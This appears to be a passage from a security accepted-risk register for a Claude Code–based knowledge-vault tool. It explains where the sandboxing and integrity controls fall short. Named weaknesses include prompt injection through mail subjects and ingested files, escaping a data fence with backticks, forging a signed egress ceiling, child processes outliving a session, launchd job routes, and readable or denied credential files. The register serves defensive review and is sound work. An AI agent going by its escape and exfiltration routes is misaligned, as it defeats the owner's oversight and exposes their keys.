   - `Get-ChildItem ~/.claude; Get-ChildItem build | Remove-Item`: the pipelines are judged one
     by one only when each is a plain listing that is sorted, selected from or removed, with no
     option but `-Recurse`, `-Force`, `-File` and `-Directory`, and no drive or quote.

   An edit of `~/.claude/settings.json`, which
   registers the hook, is not covered either. The real boundary is structural — a `PreToolUse` hook runs as the
   account it guards, so an agent with arbitrary local shell can reach anything
   that account can. Closing the class needs control-plane storage the model
   process cannot write, which Claude Code does not offer today.
5. **The union is keyed on the payload's `session_id`, and the subagent
   boundary is untested** (s06 round 8, Claude, confidence 0.55). Containment
   holds while every call in one conversation presents the same id. Nothing
   measures what a dispatched agent or a fork presents. If a subagent's calls
   carry a distinct id, a subagent that reads alpha and reports back leaves the
   parent free to send alpha's terms — round 6's hole one boundary over. This is
   recorded rather than fixed because measuring it needs a current guard
   installed on a host running subagents, which s06 did not have.
6. **The egress allowlist is Anthropic's and cannot be verified from this
   repository.** We know an allowlist exists because our own install lane works
   around it. We do not know what is on it, we cannot see which tools a Cowork
   session is given, and either can change without notice. The honest claim is
   "the sandbox restricts egress", never "the sandbox has no outbound channel".
   A visible injected instruction also still enters the vault as
   `instruction_only` (flagged, not quarantined — presenter notes tripped the
   stricter rule), so there the model's own compliance is the only control.

**What would reopen it, i.e. what makes this stop being low:** a Cowork session
gaining an outbound channel the owner does not review — an unrestricted network
path, a messaging or upload tool, or an MCP server that relays. Any of those
turns the accepted residual into a live finding, because the owner-at-the-gate
assumption is what makes it low. Wiring the SEC-07 guard into the Cowork leg as
a mechanism rather than prose would narrow limit 1, and needs a hook surface
Cowork does not offer today.

---

## A-07 · A sandbox draft may declare itself a `decision`

**Raised as:** M-8's third leg, 2026-09-02. `brain dossier` answers
decision-state questions by separating a DECISION layer from the sources under
it, and membership of that layer is exact equality on `type: decision`
(`core/_retrieval.py`). A draft captured on the untrusted Cowork leg carries
`provenance.trust: untrusted`, and nothing looked at its `type`. So text a
sandboxed agent wrote — including text an ingested document told it to write —
can arrive holding the standing of a settled decision rather than a proposal.

The proposed fix was a rewrite: in the untrusted lane, `type: decision` becomes
`type: note` and the drain records `provenance.rewritten_type: decision`
alongside `provenance.trust`.

**Ruling: the owner REFUSED it, 2026-09-02 (loss L7).** Their words: *"Size bound
only. Keep the ability to create a decision note from the sandbox; apply the
256 MB uncompressed quarantine bound to Office files."* The approval was
recorded as `modified`, and its `modified_spec` — the binding sentence — reads
*"Quarantine a Word or PowerPoint file whose uncompressed size exceeds 256 MB;
leave sandbox drafts that declare type decision unchanged."* The size bound
shipped; the rewrite was not built (`grep -rn "rewritten_type" src tests tools`
returns zero hits, checked 2026-09-02 — the only occurrences anywhere are the
two in this entry).

**The reasoning.** The sandbox is where the owner works. A decision reached
there is still their decision, and a lane that silently demotes it produces a
worse failure than the one it prevents: the note reads as a proposal, the
dossier's decision layer is missing something real, and nothing in the note
says why. Reclassifying a person's own conclusion is not a control the machine
gets to apply on its own.

**Two lanes reach this, and they are not equally bounded — say so.**
- **The Cowork/VM lane is bounded by a human.** The VM only ever calls
  `draft_capture`, which stages into `capture-inbox/` and never signs, indexes,
  or opens the WAL. A `type: decision` draft from the sandbox enters the
  decision layer only when the HOST commits it — `brain write` / the drain, on
  the owner's machine.
- **The weekly synthesis sign-drain is NOT.** It runs headless and signs what
  it drains through `brain write --untrusted-author`, so an LLM-written
  `type: decision` note lands in the decision layer with no owner in the loop.
  Both lanes share `draft_drain.sanitize_untrusted_note`, which is what stamps
  `provenance.trust: untrusted` — and that sanitiser strips host-only
  provenance, refuses a duplicate id and keeps the id inside its subtree, but
  it deliberately does not touch `type`.

**What that has already produced, measured not guessed.**
`_evidence/security-followup/s04-untrusted-decisions.txt` (2026-09-02) counted
notes carrying BOTH `provenance.trust: untrusted` and `type: decision` across
every registered vault: **32** — 0 in this checkout's `vault/`, and all 32
across the operator's two other registered vaults (31 and 1). So this is not a
hypothetical residual; it is a standing one, and the register has to say the
number rather than imply zero.
Not one of them was mutated by this session: the owner refused the rewrite, and
retro-classifying 32 of their own notes is exactly the call the refusal
reserves to them.

**What still bounds the damage.** `dossier` reports every decision with its
`tensions` — newer sources that post-date it — so a decision the corpus has
moved past shows as contested rather than as quiet authority; and `type` is one
field of a note whose `provenance.trust` is right there beside it, readable by
anyone auditing the layer.

**What would reopen it:** a Cowork draft landing signed with no host step (the
A-06 inbound mirror, closed 2026-09-01 — that is the version of this that was
NOT accepted), or evidence that a specific untrusted-authored `decision` note
changed an answer the owner would have given differently. The 32 above are the
place to look first. The narrower fix available without touching `type` at all,
if the owner ever wants it, is to have `dossier` mark an untrusted-authored
decision in its output — reporting the provenance rather than overriding the
owner's word, which is the thing L7 refused.

---

## A-08 · The weekly synthesis model writes free text into session memory

**Raised as:** M-6's second leg, 2026-09-02. The weekly synthesis session runs
headless, reads the vault, and is handed `Edit` on `<vault>/.brain/memory/**`
(`scripts/brain-synthesis.sh:174`, and its byte-identical `_assets` twin). Its
prompt tells it to queue dated entries into `hot.md` when the maintain
heartbeat looks stale (`brain-synthesis.sh:56` — "the scheduled umbrella cannot
report its own death, so this weekly session is its watchdog"). Session memory
is exactly what the next session's start hook pastes back in. So a model that
read an ingested document has a pen on the file the next session reads first.

The proposed fix was to take the pen away: the model reports through its run
output, and the engine writes a fixed-shape summary line instead.

**Ruling: the owner REFUSED it, 2026-09-02 (loss L5).** Their words: *"Refused.
Keep today's behaviour: the weekly synthesis model keeps writing free text into
session memory. Recorded as an accepted risk."* The grant stands, no
`synthesis_memory.py` was written, the watchdog duty stays with the model, and
no test asserts the grant is absent — a test demanding that would fail
correctly-built work.

**The reasoning.** The free text is the value. A fixed-shape line can say
"3 invariants regressed"; it cannot say what the run actually noticed, and the
whole point of `hot.md` is a record a human *may* read (the PUSH interaction
model, 2026-07-13). Trading the one surface that carries judgment for a counter
is a worse system, and the owner is the one who reads it.

**What bounds it, and this is the part that changed on 2026-09-04.** The
residual was never "the model writes prose"; it was "that prose reaches the
next session as instructions". Until M-6's fence work that was a live path: the
injection block was wrapped in triple backticks, so a line of three backticks
in `handoff.md` closed it and everything after arrived as prose the model reads
as instruction — measured, `_evidence/security-followup/s08-fence-before.txt`.
Both session-start hooks now delimit with a marker minted per run, which the
writing model cannot know and the sanitizer strips if a line carries it. The
model still holds the pen; what it writes can no longer END the data block
early and gain the authority of the text around it.

**Do not read that as more than it is — both reviewers of 2026-09-04 said so
independently, and they were right.** A marker fence closes STRUCTURAL escape.
It does not make a model immune to a directive sitting *inside* a block that is
labelled as data: the hook concatenates the notes into `additionalContext`,
which arrives as text in the model's context, not as a parsed data structure
the runtime enforces. Content that never touches the delimiters can still say
something a session chooses to act on. The label and the five sanitiser regexes
are what argue against that, and an argument is not a boundary.

The one fix that WOULD be a boundary is not injecting model-authored free text
at all — which is exactly loss L5, and the owner refused it above. So this is
the shape of the residual, stated plainly: the channel is structurally sound,
the content is trusted by convention, and that is a deliberate trade the owner
made with the reasoning three paragraphs up.

Two narrowings worth recording, both measured 2026-09-04. The pen covers three
files — `handoff.md`, `hot.md`, `lessons.md` — but the start hook injects only
`handoff.md` (and the recent-commit list). `hot.md` and `lessons.md` are
scaffolded by the hook if absent and never read into context by it, so they
reach a session only when one opens them deliberately, outside this fence.

Two narrower bounds were already there and still are: the grant is `Edit`, not
`Write`, so the session can rewrite the three scaffolded files but cannot
create new ones under `.brain/memory/`; and the session runs sandboxed with
`Bash`, `WebFetch`, `WebSearch` and `Agent` denied and every network domain
blocked, so what it writes is the only thing it can do with what it read.

**What would reopen it:** a session-start path that injects session memory
without the marker fence (a third harness copying the old hook, or a consumer
reading `handoff.md` directly), or evidence that a synthesis-written entry
steered a later session — the fence makes that observable, since anything
claiming authority now sits visibly inside a labelled data block.

---

## A-09 · Windows hosts get no SEC-07 egress guard

**Superseded in part, 2026-12-27.** `install()` now registers the guard on Windows as a
direct Python command (`hooks/session_hook.py`), so the text below is the 2026-09-04 state.

**Raised** by the s08 adversarial gate, round 3 (Codex, HIGH), 2026-09-04.
**Accepted** the same day, as the least-bad of two measured states.

The guard is a POSIX shell script whose engine and registry pins must be
absolute paths starting with `/`. The installer writes them as NATIVE paths, so
on Windows they read `C:\Users\...` and the guard refuses — fail-closed, by
design. Its matcher covers `WebSearch|WebFetch|Bash|PowerShell|Write|Edit|
NotebookEdit|Read|Grep|Glob|mcp__.*`, so this is not a degraded guard. It is a
host on which every useful tool call exits 2, arriving through `brain update`,
which runs the installer unconditionally.

Measured on a POSIX box by writing each pin in the Windows shape, against the
real guard with a real registry:

    control, POSIX pins                     rc=0
    Windows-style engine pin                rc=2
    Windows-style registry pin              rc=2

**What was done.** `install()` now DECLINES to place or register the guard when
`os.name == "nt"`, and reports `skipped-unsupported-os` with `ok = False` and a
symptom naming the gap. The other hooks still install: the session-memory hook
is plain shell with no pins, and losing it would cost the owner their
degradation banner for no reason. Regression test:
`tests/test_session_hook.py::test_the_egress_guard_is_not_installed_on_windows`,
which also asserts the POSIX install still happens.

**What is accepted.** A Windows host runs with NO egress classification on
outbound tool calls. That is a real hole, and it is why the row reports
`ok = False` every session rather than being silently skipped.

**Why not fix it properly.** Normalising the pins into whichever form the
host's bash wants — Git Bash `/c/...`, MSYS, WSL — cannot be verified from a
POSIX box, and the guard's containment logic makes POSIX assumptions well
beyond the pins. An unverified workaround inside a fail-closed security path is
worse than a stated gap. Closing this needs a real Windows host and an
acceptance test proving one local call passes and one protected egress call is
blocked after install and after update. The only Windows CI signal this project
has runs on the export repo and does not exercise the hook installer.

---

## A-10 · A plaintext backup restores with no manifest check

**Raised as:** the Low-tier finding paired with `backup.py`'s restore path,
2026-09-02. A plaintext backup restores whether or not its manifest file is
present and matches — an old or hand-copied backup with no manifest, or one
whose manifest was edited, restores exactly like a verified one.

**The proposed fix:** refuse to restore a plaintext backup unless its manifest
is present and matches, with `--no-manifest` as an explicit opt-out for the
case a manifest genuinely does not exist.

**Ruling: the owner REFUSED it, 2026-09-02 (loss L8).** Their words: *"Refused.
Keep today's behaviour: a plaintext backup restores with no manifest check.
Recorded as an accepted risk."* `backup.py` is untouched (s09, 2026-09-04).

**The reasoning.** Not recorded beyond the refusal itself — the loss framed the
trade as "you lose the ability to restore an old backup whose manifest is
missing without passing `--no-manifest`", i.e. the fix's own escape hatch was
judged not worth the default friction it adds to every other restore.

**What is accepted.** Restoring a plaintext backup gives no signal that its
contents match what was actually backed up — a corrupted, truncated, or
hand-edited backup restores silently, indistinguishable from a good one.

**What would reopen it:** a restore from an unverified backup producing a
vault state the owner did not expect, or a decision to add the manifest check
back as opt-in rather than default.

---

## A-11 · The `.xlsx` expansion residual sits inside L7's own boundary

**Raised as:** a carried-forward finding from s11 (`CARRIED-FORWARD.md`),
2026-09-04. `src/brain/ingest/handlers/xlsx.py` bounds only the COMPRESSED
file on disk — `MAX_XLSX_BYTES` (100 MB, `xlsx.py:21`, quarantine reason
`file_too_large`) — then calls `openpyxl.load_workbook()` **twice**
(`xlsx.py:33` and `:39`, once for cached values and once for raw formulas),
so the uncompressed expansion an attacker controls is paid twice and bounded
never. `docx.py` and `pptx.py` route through the shared
`ooxml_expansion_gate()` (`base.py:135`), which bounds the UNCOMPRESSED
size at `MAX_OOXML_UNCOMPRESSED_BYTES` (256 MB) before construction; `xlsx.py`
does not call it and never has.

**This is a residual to record, not a gap to close.** Loss L7's `modified_spec`
(2026-09-02) is explicit: *"Quarantine a Word or PowerPoint file whose
uncompressed size exceeds 256 MB…"* — Word and PowerPoint only. `.xlsx` was
never in scope for this plan's size bound, so its absence here is not an
unresolved item from L7; it is a standing gap the owner has not been asked
about.

**Why two size constants that look like the same thing measure different
things.** `MAX_TOTAL_DECLARED_BYTES` (500 MB, `zip.py:27`) is the generic
`.zip` handler's cap on the SUM of every member's DECLARED (pre-decompress)
size across an ordinary `.zip` archive ingested directly — it has no OOXML
awareness and applies to `.zip` files, not to `.docx`/`.pptx`/`.xlsx` (which
are also zip containers, but are routed through their own dedicated
handlers, never through `zip.py`). `MAX_OOXML_UNCOMPRESSED_BYTES` (256 MB,
`base.py:61`) is a narrower, OOXML-specific bound on cumulative UNCOMPRESSED
bytes actually read back out of a `.docx`/`.pptx` archive, enforced by
`ooxml_expansion_gate()` before `python-docx`/`python-pptx` ever constructs
an in-memory tree. They are not redundant: one guards a generic zip's
declared-size total, the other guards actual decompression cost for the two
Office formats the owner approved a bound for. `.xlsx` sits in neither.

**What is accepted.** An `.xlsx` file under 100 MB compressed can still expand
to an arbitrarily large in-memory workbook, twice, with no cap — the same
class of resource-exhaustion risk L7 closed for `.docx`/`.pptx`.

**What would reopen it:** the owner asking for `.xlsx` to be bounded the same
way, or a measured incident (OOM, hang) traced to an oversized `.xlsx`
ingest — at which point applying `ooxml_expansion_gate()` (or an
`.xlsx`-specific equivalent, since `openpyxl`'s streaming reader does not
expose the same zip-member introspection `base.py` uses) to `xlsx.py` closes
this the same way `docx.py`/`pptx.py` were closed.

---

## A-12 · The concealment verdict is a declaration, not a provenance claim

**Raised as:** four adversarial-review rounds against s05c, 2026-09-04.
Owner ruling the same day, after the round-4 verdict and a three-option card.

**What the verdict is.** Ingest searches a document for text hidden from a
human reader and records the finding in the note's `injection_assessment.*`
frontmatter. `sync` and `rebuild` both project that record into one
`notes.concealment` column through `injection_fold.retrieval_verdict`
(`index/_planning.py:44`), and every read verb carries it on every row.

**What was attempted, and why it was withdrawn.** `clean` was designed to be
a positive assurance backed by the audit chain. Each review round found a
different way to mint it on bytes that had not earned it, and each fix created
the next defect:

| Round | `clean` was granted to | Fixed by |
|---|---|---|
| 1 | MALFORMED frontmatter | fail closed on a non-integer count |
| 2 | bytes `sync` had REFUSED (VULN-3387) | a content_hash guard on the backfill |
| 3 | bytes the audit chain never SIGNED | `_demote_unaudited` on the sync path |
| 4 | any note after `brain rebuild`, and any note once `audit.jsonl` was unreadable | — withdrawn instead |

Round 4's two defects were reproduced by execution before the ruling:
`brain rebuild` re-derives the verdict through the same `_plan_note` with no
audit facts at all (and `sync` escalates into `rebuild` on a schema mismatch
or an embed-model change, `index_stages/sync.py:74,84`), and a `chmod 000` on
`audit.jsonl` made round 3's gate inert — which for this field means granting
the assurance rather than refusing a downgrade. Transcript and probe output:
`_plans/security-followup-2026-09-01/_evidence/security-followup/s05c-surface-inventory.txt`.

**What is accepted.** `clean` means the note's frontmatter declares a
completed scan that found nothing. Nothing verifies those bytes were signed,
so an out-of-band edit of `injection_assessment.hidden` to `0` makes a note
read `clean`, and the same edit erases a real `hidden:<n>`. `clean` is not
evidence a note is unaltered and no control may be built on it. The three
conventions files, the `retrieval_verdict` docstring, the eight MCP tool
descriptions and the CHANGELOG all say so, and
`tests/test_concealment_retrieval_c_series.py::test_e_clean_is_not_a_provenance_claim`
pins it so the limit stays visible rather than latent.

**What is NOT affected.** The VULN-3387 downgrade guard is a separate control
over the same bytes and is untouched — an unexplained classification downgrade
is still refused unless the chain or an owner disposition explains those exact
bytes. `verify-audit --check-content` still reports the edit as unexplained
drift. What the concealment vocabulary buys is a reader who is TOLD when the
record says text was hidden.

**What would reopen it:** applying the projection guard at the ONE point that
produces the verdict (`_plan_note`) rather than at its callers, with `sync`
AND `rebuild` supplying audit facts and an unreadable chain failing closed.
Round 4's reviewers both recommended that shape. It was not taken because it
is the fifth patch in a class where three of the previous four created the
next defect, and because the assurance it protects is one no surface prints.

## A-13 · The VM egress ceiling verifies with a key the VM can rewrite

**Raised as:** Codex Security finding `2daadd6f` ("VM can forge the signed
egress ceiling via its mutable anchor"), medium, against `39e0e31` (v0.20.31).
Re-checked 2026-09-05 on master `1f5c2e71`; owner ruling the same day.

**What the finding says, and it is right.** `vm_ceiling.resolved_ceiling`
verifies `vm-egress-tier.signed` with the public key in `pinned-verify.json`,
and both files resolve through `cowork_staging.staging_root` or
`$BRAIN_RUNTIME_DIR` — the staging directory on the mount, which the sandbox
can write, or a directory the sandbox names. The `vault_id` check compares the
two files with each other. A VM session that generates its own Ed25519 pair,
writes both files and asks for `--max-tier MNPI` gets the clamp raised to
`MNPI` with provenance `signed-file`. Reproduced by execution 2026-09-05 at
the redirected path AND at the default staging root. No host key is needed.

**What is accepted, stated plainly.** The signed ceiling is a preference the
host records, not a confidentiality boundary. A control on the VM leg that
reads its own root of trust from the mount cannot be one: every staged file
sits where the sandbox can write, and Cowork offers no location it cannot.
`vm_ceiling`'s docstring, the bootstrap comment and the 0.20.31 CHANGELOG
entry said "a source the VM cannot forge"; that sentence is withdrawn, and
`tests/test_vm_ceiling.py::test_the_anchor_is_forgeable_from_the_mount` pins
the limit so it stays visible rather than latent (the same shape as A-12).

**Why the forged ceiling reaches no data.** Since A-05 closed (2026-09-01)
the vault and the published snapshot are OFF the Cowork mount: the installer
refuses to publish a snapshot inside an attached workspace, and both live
workspaces on the reference host carry no snapshot, no index and no anchor
(`brain doctor`, the VULN-3385 leak row, 2026-09-05). The role=vm CLI
therefore has no note body to surface at any ceiling. Cowork reads go through
the host `brain-mcp` broker at the HOST ceiling, with no per-caller ceiling
by the A-01 ruling. On a co-located workspace (still supported by the
installer) the Markdown is on the mount and the CLI gate was never the
boundary there. The one remaining consumer of the anchor is
`brain --role vm alerts`, whose summary the sandbox could equally forge —
that limit is already stated in `exceptions_verify.py`.

**What would reopen it:** a note body, a snapshot or a derived index landing
inside an attached Cowork workspace again (`tests/test_cowork_staging_off_the_mount.py`
fails), or a per-caller ceiling being introduced on the broker leg that
reads its decision from the mount.

---

## A-14 · The host serves a note's current bytes, signed or not

**Raised as:** the pentest team's re-test of VULN-3387, 2026-09-11: "the
vulnerability is fixed, but only for role VM. For role HOST the changed,
unsigned content is visible after `brain sync` and `brain sync --publish`. Is
this the expected behaviour?" — with the note that the change is to the note's
CONTENT, not its classification. Reproduced by execution the same day on a
scratch vault with the installed engine (0.20.37); owner ruling the same day.

**What the finding says, and it is right.** VULN-3387's fix has two halves.
`sync` refuses an unsigned classification DOWNGRADE and keeps the signed tier
(`index_stages/sync.py:_refused_downgrade`). `snapshot` withholds from the VM
copy any note whose current bytes match nothing the chain signed and no
disposition explains (`snapshot.py:_withhold_paths`) — content edits included.
Neither half touches the host's own index: after a body edit on disk, host
`get` returns the edited body, `sync --publish` records `withheld_drift: 1`,
`--role vm get` returns `not_found`, `verify-audit --check-content` reports
`1 unexplained`, and `doctor` carries the warning row.

**What is accepted, stated plainly.** The host reads the file, because the
file is the truth and the index a disposable cache. The owner edits notes in
an editor and those edits never pass the signing path; a host that refused
unsigned bytes would drop every hand edit from retrieval until re-signed, and
would not stop the only actor it could apply to — whoever can write the host
vault as the owner can also run `brain write` as the owner. The residual is
therefore: a process running with the owner's permissions can rewrite a note
and the host serves the rewrite. It is bounded by detection (INT-02: the
chain keeps the signed hash, the drift reads `unexplained` until ruled on)
and, since 2026-09-11, by the hit itself: the egress chokepoint stamps
`drift: unexplained` (or `explained`, once triaged) on every surfaced note
whose current bytes differ from what the chain signed
(`egress.py:_mark_drift`, `core/_audit.py:drift_marker`). Negative-only by
design — an ABSENT field is not an assurance, and covers a path the chain
never bound, the VM leg, an unreadable chain or an unreadable file; the read
path mints no positive provenance claim (A-12).
`tests/test_drift_inline_marker.py` pins both the marker and its silence.

**What is NOT affected.** The VM half is unchanged: the Cowork leg has had no
write access to the vault since A-05 closed (2026-09-01), and a drifted note
never reaches its snapshot. The injection question a rewritten note raises
(the row still reads `content_trust: curated`) is A-06's, and A-06's controls
apply unchanged.

**What would reopen it:** a note body reaching the VM snapshot with
`withheld_drift` at 0 while `verify-audit` reports it unexplained
(`tests/test_snapshot_drift_withhold.py` fails), or a host read surface that
bypasses `egress.apply_gate` and so carries no marker.

---

## A-15 · The sheet's build session keeps outbound network, and its merges run in the nightly

**Raised as:** the owner's own ruling, 2026-09-18 (plan *The Sheet Talks
Back*). A headless Claude Code session may talk to him on the COS morning sheet
and build changes to this repository. It reads text strangers wrote (mail
subjects and sender names reach the sheet), it edits files, and it runs
commands. The design is `docs/adr/0014-sheet-session-listener.md`.

**What bounds it.** The operating system, not a prompt — with one hole that is
named in item 5 rather than papered over.

**The profile DENIES BY DEFAULT** (owner ruling 2026-09-18, part A; it was
`(allow default)` plus a deny list until then, and every adversarial pass
found the next channel nobody had named). `(deny default)` is the first rule
and the measured allow list is the whole of the rest: fork, `sysctl-read`,
outbound IP plus the one unix socket name resolution runs over
(`/private/var/run/mDNSResponder`), file reads with the denies below on top,
writes to the two folders named next, and execution of exactly ONE folder —
the one holding the installed `claude` binaries. The allow list was derived by
running the real thing and reading the sandbox violation log, not by guessing.

**The session has NO code execution at all**, by two independent rules.
Part A: no shell, no `git`, no `ruff`, no `python3`, no `/usr/bin/security`,
no `/usr/bin/shortcuts` — nothing outside that one folder can start. Part B
(the same ruling): `Bash` is off the tool list, on `--tools` and
`--allowedTools` both. Measured live on 2026-09-18, judged on the filesystem
rather than on what the model said: asked to create a file with `touch`, the
session under the production profile WITH `Bash` granted answered "No suitable
shell found" and created nothing; under a control whose exec allow is wide and
`Bash` granted it created the file; under that same wide control with the
session's own tool list it created nothing.

It can write its own session folder and its own transcript folder, and nothing
else. It cannot CHOOSE those two: both are
the paths the launcher computed, and a launch is refused the moment either
stops resolving to itself, so a session that swaps its folder for a symlink
gets no launch instead of a grant on the link's target. Reads of the vault's whole workspace
folder (vault-derived copies such as the deliverables shelf live beside the
vault), the vault, the overlay, the app-data base, `~/.brainiac`, `~/.brain`,
the other Claude Code transcripts, `/tmp/claude-<uid>` (Claude Code's own
scratch base, which holds every other project's session files), `~/.ssh`,
`~/.aws`, `~/.config/gh`, `~/Library/Keychains` and `~/Library/LaunchAgents`
are refused, each at its resolved path. The session's environment is an allow-list, so the audit key's
custody variables (`BRAIN_AUDIT_KEY_PEM`, `BRAIN_AUDIT_KEY_CMD`) never reach
it. The listener's loopback port
is refused. **It cannot start a job**, which would run outside the sandbox as
the owner — and since part A that is true twice over. MEASURED 2026-09-18:
`/bin/launchctl`, `/usr/bin/open`, `/usr/bin/osascript` and
`/usr/bin/shortcuts` all fail to start under the production profile even with
their NAMED denies taken out, because the default refuses every exec the allow
list does not cover. The named denies and the LaunchServices / Apple Event
Mach denies are KEPT as defence in depth, and each still bites under a profile
whose exec allow is wide — which is how the probe proves them. Item 5 below
carries what none of this closes. Each of these was
shown refused against a known positive that wrote, read or connected without
the sandbox
(`tools/cos_sheet_session_probe.py`; transcript in the plan's
`_evidence/sheet-talks-back/s01-boundary-probe.txt`).

**What is accepted, stated plainly.**

1. **Outbound network is open to a session that reads outsider text.** The
   model needs the network, and Seatbelt cannot filter by host name. A prompt
   injection in a mail subject can therefore make the session send anything
   it can READ to anywhere. It is IP-only now, plus the single unix socket
   name resolution runs over: a bare `(allow network-outbound)` also permitted
   AF_UNIX connects, and adversarial pass 3 reached a socket in
   `/private/tmp/cc-socks` through exactly that (MEASURED both ways,
   2026-09-18). What it can read is bounded by the read list
   above; it can still read the rest of the owner's home folder outside
   those roots and this repository's source. Named because they are the ones
   that matter most: **two settings files stay READABLE**, and either can
   hold MCP server settings with API keys in them — **`~/.claude.json`**
   (about 265 KB — every Claude Code session rewrites it, so the exact size
   moves within hours and no number here stays true) and the Claude Desktop config,
   **`~/Library/Application Support/Claude/claude_desktop_config.json`**
   (27,516 bytes, measured 2026-09-19; both are mode 0600 and under no denied
   root). Writing either
   is refused, and that is the escape this profile was built to stop; reading
   them is not.

   **One read surface was BOUNDED on 2026-09-19** (adversarial pass 4). The
   deny list stopped at the home folder, and Claude Code's own scratch base
   does not live there: `/tmp/claude-<uid>` holds one folder per PROJECT and
   session, and pass 4 read 66,338 bytes of ANOTHER project's scratchpad file
   out of it while `~/.claude/projects` was denied. That whole base is
   read-denied now, at its resolved path, derived from the running uid rather
   than hard-coded. Nothing under it is carved back out, because the client
   asks for nothing there: measured against a matched control without the
   deny, `claude -p` started, authenticated and answered identically, and the
   sandbox violation log carried ZERO lines naming that base. The session
   keeps a scratch area of its own — `CLAUDE_CODE_TMPDIR` puts that base
   inside the session folder — and the probe proves both halves
   (`claude-tmp-base:other-session-scratchpad` refused,
   `claude-tmp-base:own-scratch-still-reads` reads).
2. **Merged code runs unsandboxed in the next nightly.** The nightly executes
   `tools/` from the main checkout at 02:00, as the owner, against the live
   mailbox. Once a change is merged, no sandbox applies to it. The only
   controls are the gate (listener code, policy from `master`, run sandboxed on
   the merge result) and the owner reading the diff before Merge enables.
3. **A child process can outlive its session.** A child started in its own
   session survived a process-group kill (measured 2026-09-18), and macOS has
   no container short of a separate user. So every later step consumes
   immutable hashes, every gate run gets a never-reused path, and the merge
   tree and the diff come from the listener's own review repository.

4. **The session's Claude token can leak; the signing key in the launcher's own
   app-data base cannot be reached.**
   Owner ruling 2026-09-18, option A. The session never uses the keychain
   login, because that login runs `/usr/bin/security`, the same tool that
   read the audit signing key before Plan 4. It
   logs in with a `claude setup-token` token that the launcher, outside the
   sandbox, reads from its own keychain item and hands over on a pipe
   (`CLAUDE_CODE_OAUTH_TOKEN_FILE_DESCRIPTOR`): never argv, environment or a
   file. The profile refuses executing `security`, reading
   `~/Library/Keychains` and looking up the keychain daemons. What is
   accepted: the claude process holds the token, so a session in full control
   of it could send the token out. A leaked token is revocable and can only
   make model requests. The signing key is not revocable that way. It is out
   of reach of everything measured here — but read item 5 before treating that
   as absolute: a session that starts a job escapes the sandbox entirely, and
   one route to starting one is closed only by an unmeasured rule. Detail and the measurements:
   `docs/adr/0014-sheet-session-listener.md` (that ADR now lives in `brainiac-cos`), "The keychain: closed by token
   login".

   **What the promise rests on since Plan 4 (owner decisions A1 and B1,
   2026-11-30, ADR-0017).** Both keys are now owner-only FILES in
   `<app-data base>/keys/`. Since Plan 4 the promise holds for ONE place only:
   the key folder inside the launcher's own app-data base. Four things guard
   it today:
   - **The sheet profile.** It read-denies the launcher's whole app-data base,
     which holds its own key folder (`protected_read_roots`, `app_base`,
     `brainiac-cos` `tools/cos_sheet_session.py`, read on 2026-12-04).
   - **The key store's own overlap rule** (ADR-0017 §4.12): it refuses a key
     folder that overlaps a registered vault, deliverables or VM-visible root,
     at create and at read. Vault, shelf, projection, snapshot and Cowork
     registration and staging refuse the same overlap from the other side, for
     the current key folder and every folder a key-use record names.
   - **A name check on every Cowork tree.** Cowork registration, staging, both
     installer layouts and the model copy also refuse a tree that holds a file
     with a key file name, so a key folder that no record names is caught too.
     What no check here sees: a copy or hard link of a key under another name,
     or a model folder that someone changes between the check and the copy.
   - **No Brainiac artifact carries the key.** `tests/test_keystore_containment.py`
     proves it for snapshot publish, the `brain backup` tarball (with the key
     folder inside the vault, with or without a key-use record), `brain
     project` output, the clean-room export (a tracked key file and a tracked
     symlink that leaves the repository both stop it) and the Cowork mount
     roots. `brain project --dest` refuses a destination that holds a key
     folder, current, recorded or holding a key file by name, before it deletes
     anything, and the key files survive. `brain doctor` names every recorded
     key folder from either app-data base. Each route also has a planted-leak
     run that makes the assertion fail (`_evidence/p4-s05/containment.txt` in
     the plan folder).

   **Keep the keychain denies.** `brain keystore migrate` copies a key out of
   the keychain and never deletes the prior source (`key_import.py`), so the old copy is still
   there. The keychain denies and the token login above still guard it.

   **A key folder in any other app-data base has NO deny today.** If a host
   process runs with a different `$BRAIN_APP_DATA_DIR`, its key folder is
   outside the launcher's base and the sheet profile does not deny it.

   **Still to prove: the `brainiac-cos` patch** (not applied). Patch:
   `_plans/os-independent-key-store-2026-11-30/_evidence/p4-s05/brainiac-cos-sandbox.patch`.
   It read-denies every key folder a key-use record names, and refuses to
   launch on an unreadable record, a key folder that overlaps the session's
   own folders, or an environment that names another base or index folder. It
   ends the profile with a read and write deny by file name for both key files
   and the `.keystore-staging-` prefix, so a key created after launch is
   refused too. Its tests passed in a scratch clone of `brainiac-cos` on
   throwaway files only: two recorded key folders outside the session
   refused, a key file and a staging file created after launch refused for
   read and write while a plain file beside them stays writable, an
   unrecorded base in the environment refused, and a key folder inside the
   session folder refused at startup. Its probe arm (`key_folder_arms` in
   `tools/cos_sheet_session_probe.py`) has not run. Until the main session
   applies the patch and the probe exits 0 with every `key-*` row PASS, this
   entry claims nothing for a key folder outside the launcher's base.

   **OS backups copy the key file, by owner choice.** Time Machine, Windows
   File History and Linux home backups copy `<app-data base>/keys/` as a
   plain file; the keychain was backed up encrypted. This is a recovery route
   the owner controls, documented and not closed (ADR-0017 §3, owner decision
   A1, 2026-11-30). An owner who backs up the home folder to a shared or
   unencrypted target must exclude that folder or encrypt the backup.

5. **The bootstrap port is still there, and `(deny job-creation)` is still
   unmeasured — but nothing in the session can now reach either.** Raised by
   `gate:llm-review-high` on 2026-09-18, and part A shrank it to a residual of
   a different shape. What IS closed: every job-starting binary fails to
   start, twice over (the default, and the named deny that still bites under a
   wide exec allow); a symlink to `launchctl` is refused as well, and a copy
   of it cannot run at all (code signing, outside the sandbox too); both
   LaunchServices Mach services read `kr=1100` under a wide-exec profile where
   the matched control reads `kr=0`. What is NOT closed, stated exactly:
   `launchctl` talks to launchd on the BOOTSTRAP PORT, a task special port,
   not a looked-up service, so no `mach-lookup` rule can reach that path —
   measured, `(deny mach-lookup)` on every name left `launchctl print`
   answering back when a shell could still run. So a client written in
   PROCESS, rather than a binary that is started, is stopped only by
   `(deny job-creation)`, **and that rule is unmeasured**: proving it means
   submitting a real launchd job, which no plan session may do.
   `(deny appleevent-send)` is unmeasured for the same kind of reason. Both
   load and break nothing; that is the whole claim. What makes this a residual
   rather than a hole is that writing such a client needs code execution, and
   the session has none — `claude` is the one program that runs, and it has no
   shell tool. The reasoning chain is: no execution, therefore no client,
   therefore the unmeasured rule is never the only thing standing.
   **The complete fix is still a separate macOS user account for the session**
   (ADR 0014, "Considered options"). It was not chosen, and this is its cost.

**Still to prove, owner-run.** The auto-mode harness refused the keychain
